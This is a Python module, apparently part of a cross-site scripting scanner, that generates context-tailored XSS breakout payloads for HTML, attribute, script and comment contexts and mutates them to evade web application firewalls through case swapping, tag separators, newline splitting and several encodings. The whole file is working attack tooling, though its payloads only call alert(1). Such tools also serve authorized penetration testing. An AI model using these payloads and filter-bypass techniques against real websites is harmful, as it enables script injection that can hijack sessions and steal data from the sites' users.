"""Smart context-aware payload generation + WAF-bypass mutations."""

import re
import urllib.parse

# A canonical execution token so callers can grep for the "intended" JS.
CALL = "alert(1)"

# Context -> list of breakout payloads tailored to escape that context.
CONTEXT_PAYLOADS = {
    "html": [
        "<svg onload={c}>",
        "<img src=x onerror={c}>",
        "<script>{c}</script>",
        "<details open ontoggle={c}>",
        "<body onload={c}>",
    ],
    "attribute": [
        '"><svg onload={c}>',
        "'><svg onload={c}>",
        '" onmouseover={c} x="',
        "' autofocus onfocus={c} x='",
        '"><img src=x onerror={c}>',
    ],
    "script": [
        "';{c}//",
        '";{c}//',
        "</script><svg onload={c}>",
        "'-{c}-'",
        "`;{c}//",
    ],
    "comment": [
        "--><svg onload={c}>",
        "--><script>{c}</script>",
        "-->'\"><img src=x onerror={c}>",
    ],
    "unknown": [
        '"><svg onload={c}>',
        "<svg onload={c}>",
        "<script>{c}</script>",
        "'><img src=x onerror={c}>",
    ],
}


def smart_payloads(contexts, call=CALL):
    """Build context-tailored payloads for the given list of contexts."""
    seen, out = set(), []
    ctxs = contexts or ["unknown"]
    for ctx in ctxs:
        for tmpl in CONTEXT_PAYLOADS.get(ctx, CONTEXT_PAYLOADS["unknown"]):
            p = tmpl.format(c=call)
            if p not in seen:
                seen.add(p)
                out.append(p)
    return out


# ---------------- MUTATIONS (bypass) ----------------
def _case_swap(p):
    """Randomize tag/attr case: <svg onload> -> <sVg OnLoad>. Leaves the JS call alone."""
    def repl(m):
        return "".join(c.upper() if i % 2 else c.lower()
                       for i, c in enumerate(m.group(0)))
    # only mutate the tag/attribute name characters (letters right after < or space)
    return re.sub(r"(?<=<)[a-zA-Z]+|(?<=\s)on[a-zA-Z]+", repl, p)


def _comment_break(p):
    """Insert HTML comment-style separators inside tags: <svg/**/onload=...>."""
    return p.replace("<svg ", "<svg/**/").replace("<img ", "<img/**/") \
            .replace("<script>", "<script/**/>")


def _slash_sep(p):
    """Replace spaces inside tags with slashes: <svg/onload=...>."""
    return re.sub(r"(<[a-zA-Z]+)\s+", r"\1/", p)


def _newline(p):
    """Insert a newline/tab between tag and attribute (splits naive regex WAFs)."""
    return re.sub(r"(<[a-zA-Z]+)\s+", r"\1\n\t", p)


def _apply_encoding(p, name):
    if name == "url":
        return urllib.parse.quote(p)
    if name == "double_url":
        return urllib.parse.quote(urllib.parse.quote(p))
    if name == "html_entity":
        return p.replace("<", "&lt;").replace(">", "&gt;")
    if name == "html_dec":
        return p.replace("<", "&#60;").replace(">", "&#62;")
    if name == "unicode":
        return p.replace("<", "\\u003c").replace(">", "\\u003e")
    return p


def mutate(payload, waf=None, charset_info=None, aggressive=False, max_variants=0):
    """Return a de-duplicated list: the original + bypass variants.

    Encoding variants are added ONLY for encodings the charset probe marked viable.
    `max_variants` (>0) caps the number of returned variants per payload; the
    original payload is always kept first so a cap never drops it.
    """
    variants = [payload]
    for fn in (_case_swap, _comment_break, _slash_sep):
        v = fn(payload)
        if v != payload:
            variants.append(v)
    if aggressive or (waf and waf.get("detected")):
        nl = _newline(payload)
        if nl != payload:
            variants.append(nl)
    for name, ok in (charset_info or {}).items():
        if ok:
            variants.append(_apply_encoding(payload, name))
    # de-dup, preserve order (original stays first)
    seen, out = set(), []
    for v in variants:
        if v not in seen:
            seen.add(v)
            out.append(v)
    if max_variants and len(out) > max_variants:
        out = out[:max_variants]
    return out


def expand(base_payloads, contexts, waf=None, charset_info=None, mutate_on=True,
           max_variants=0, max_total=0, smart_on=True):
    """Full payload set: (file payloads ∪ smart_payloads) then mutated for bypass.

    Returns (payload_list, dropped_count) so the caller can report truncation.
    `max_variants` caps variants per payload; `max_total` caps the whole set.
    Set `smart_on=False` to use only the caller-provided payload file.
    """
    smart = smart_payloads(contexts) if smart_on else []
    combined = list(dict.fromkeys(list(base_payloads) + smart))
    if not mutate_on:
        dropped = max(0, len(combined) - max_total) if max_total else 0
        if max_total:
            combined = combined[:max_total]
        return combined, dropped
    out, seen = [], set()
    for p in combined:
        for v in mutate(p, waf=waf, charset_info=charset_info,
                        max_variants=max_variants):
            if v not in seen:
                seen.add(v)
                out.append(v)
    dropped = 0
    if max_total and len(out) > max_total:
        dropped = len(out) - max_total
        out = out[:max_total]
    return out, dropped
